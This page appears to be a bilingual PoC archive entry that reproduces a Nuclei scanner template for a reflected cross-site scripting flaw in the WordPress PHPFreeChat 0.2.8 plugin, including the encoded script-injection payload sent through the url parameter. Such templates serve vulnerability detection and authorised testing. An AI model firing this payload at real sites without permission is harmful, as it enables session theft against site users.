---
title: 'wp-phpfreechat-xss: WordPress PHPFreeChat 0.2.8 - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress PHPFreeChat
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-phpfreechat-xss.yaml
biupoc_url: https://poc.biu.life/ti/kuyyThdhJrpKnpwUvReS0AeSrjJJa61OjmFr2x-FZYcbCKy32L-wzvUH83lylDimhsrjbdq2wCPBGmtWMamyhVxj4B1iOnDfnf9957CcFsYhSA99v66dfA0PlQ
references:
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-phpfreechat-url-parameter-cross-site-scripting-0-2-8
- https://github.com/ping-0day/templates/blob/main/wp-phpfreechat-xss.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/wp_phpfreechat_xss/
- https://wpscan.com/vulnerability/98c87728-ea5a-4f54-ba17-2962a3a2b381/
- https://www.exploit-db.com/exploits/37485
- https://s4e.io/tools/wordpress-phpfreechat-cross-site-scripting
- https://jetpack.com/features/security/library/phpfreechat-plugin/
---

# wp-phpfreechat-xss: WordPress PHPFreeChat 0.2.8 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/kuyyThdhJrpKnpwUvReS0AeSrjJJa61OjmFr2x-FZYcbCKy32L-wzvUH83lylDimhsrjbdq2wCPBGmtWMamyhVxj4B1iOnDfnf9957CcFsYhSA99v66dfA0PlQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress PHPFreeChat
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress PHPFreeChat 0.2.8 plugin contains a cross-site scripting vulnerability via the url parameter. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: wp-phpfreechat-xss

info:
  name: WordPress PHPFreeChat 0.2.8 - Cross-Site Scripting
  author: daffainfo
  severity: high
  description: WordPress PHPFreeChat 0.2.8 plugin contains a cross-site scripting vulnerability via the url parameter. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.
  reference:
    - https://www.exploit-db.com/exploits/37485
    - http://web.archive.org/web/20210120061848/https://www.securityfocus.com/bid/54332/info
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
  metadata:
    max-request: 2
  tags: xss,wp-plugin,edb,wordpress,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: word
        internal: true
        words:
          - '/wp-content/plugins/phpfreechat/'

  - method: GET
    path:
      - '{{BaseURL}}/wp-content/plugins/phpfreechat/lib/csstidy-1.2/css_optimiser.php?url=%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "</script><script>alert(document.domain)</script>"
        part: body

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100ecf1c447bfd5d6215a0f82930415fbe05c46094c121aa31b240561960393941a022013dd2ad2b551f5fd26e9d080f694a7a5469968393fc5680459686838d416097f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-phpfreechat-xss-wordpress-phpfreechat-0-2-8-cross-site-scripting.yaml`](../../pocs/2025/2025_wp-phpfreechat-xss-wordpress-phpfreechat-0-2-8-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-phpfreechat-xss.yaml
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-phpfreechat-url-parameter-cross-site-scripting-0-2-8
- https://github.com/ping-0day/templates/blob/main/wp-phpfreechat-xss.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/wp_phpfreechat_xss/
- https://wpscan.com/vulnerability/98c87728-ea5a-4f54-ba17-2962a3a2b381/
- https://www.exploit-db.com/exploits/37485
- https://s4e.io/tools/wordpress-phpfreechat-cross-site-scripting
- https://jetpack.com/features/security/library/phpfreechat-plugin/
